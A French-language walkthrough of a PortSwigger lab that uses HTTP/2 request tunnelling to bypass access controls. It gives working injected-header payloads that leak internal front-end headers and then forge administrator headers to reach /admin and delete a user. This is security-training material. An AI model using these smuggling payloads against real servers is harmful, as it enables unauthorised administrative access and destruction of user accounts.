---
icon: right-left
---

# Bypass des contrôles d’accès via le tunneling HTTP/2

### Bypassing access controls via HTTP/2 request tunnelling

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling/lab-request-smuggling-h2-bypass-access-controls-via-request-tunnelling" %}

#### **Description du laboratoire**

Ce laboratoire est vulnérable au _request smuggling_ car le serveur frontal rétrograde les requêtes HTTP/2 en HTTP/1 tout en assainissant mal les noms d’en-têtes entrants.\
Pour résoudre le labo, il faut accéder au panneau d’administration situé à **/admin** en tant qu’administrateur, puis supprimer l’utilisateur **carlos**.

Le serveur frontal ne réutilise pas la connexion avec le serveur interne : il n’est donc pas vulnérable aux attaques classiques de _request smuggling_. En revanche, il reste exposé au **tunneling HTTP/2**.

#### **Étude du comportement du serveur**

On commence par insérer un en-tête personnalisé, par exemple :

{% code title="Name:" %}
```http
Test: Testing
Host: jord4n.pro
Value:
```
{% endcode %}

<pre class="language-http" data-title="Value:"><code class="lang-http"><strong>value
</strong></code></pre>

<figure><img src="../../.gitbook/assets/{02EEF99B-E4B8-44D9-B392-1930926643C7}.png" alt=""><figcaption></figcaption></figure>

Le serveur renvoie alors une erreur, indiquant que l’en-tête est injectable.

<figure><img src="../../.gitbook/assets/{6CD118FF-6685-4DD2-9BDC-245E756576B0}.png" alt=""><figcaption></figcaption></figure>

Ensuite, si l’on place dans le moteur de recherche quelque chose comme :

{% code title="Name" %}
```http
Test: testing
Content-Length: 100

search=testing
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8B7E0FDC-57D6-4207-9384-EEF88569A778}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{611419D9-7309-45E6-ACA2-0A358C186459}.png" alt="" width="316"><figcaption></figcaption></figure>

le serveur frontal se retrouve confus à cause de cet en-tête supplémentaire.\
En augmentant le **Content-Length** à environ **150**, on observe que le serveur renvoie des en-têtes internes :

```http
cookie: session=hGFEdnaCHTLJR2gv68Qj600nBECAmCeL
X-SSL-VERIFIED: 0
X-SSL-CLIENT-CN: null
X-FRONTEND-KEY: 7732064356452682
```

<figure><img src="../../.gitbook/assets/{0C23708B-B47F-457F-8A9A-4CE68702C014}.png" alt=""><figcaption></figcaption></figure>

#### **Construction de la requête tunnelisée**

On injecte maintenant une nouvelle séquence d’en-têtes :

```http
Test: testing

GET /admin HTTP/1.1
Host: 0a4d00060452b3308271d30100b100ec.web-security-academy.net
X-SSL-VERIFIED: 1
X-SSL-CLIENT-CN: administrator
X-FRONTEND-KEY: 7732064356452682


```

Pour permettre au tunneling de fonctionner correctement, on place la bonne méthode (HEAD ou GET selon le cas) ainsi que la route souhaitée.

<figure><img src="../../.gitbook/assets/{1D9C6CC5-B1B4-43D7-9F2A-F9FF11F9088F}.png" alt=""><figcaption></figcaption></figure>

On accède alors au panneau d’administration, où apparaissent les utilisateurs **wiener** et **carlos**.

<figure><img src="../../.gitbook/assets/{AD63DC03-93A1-4F32-8FF1-106F1CB19326}.png" alt=""><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur**

La suppression se fait en envoyant une requête tunnelisée similaire :

```http
Test: testing

GET /admin/delete?username=carlos HTTP/1.1
Host: 0a4d00060452b3308271d30100b100ec.web-security-academy.net
X-SSL-VERIFIED: 1
X-SSL-CLIENT-CN: administrator
X-FRONTEND-KEY: 7732064356452682


```
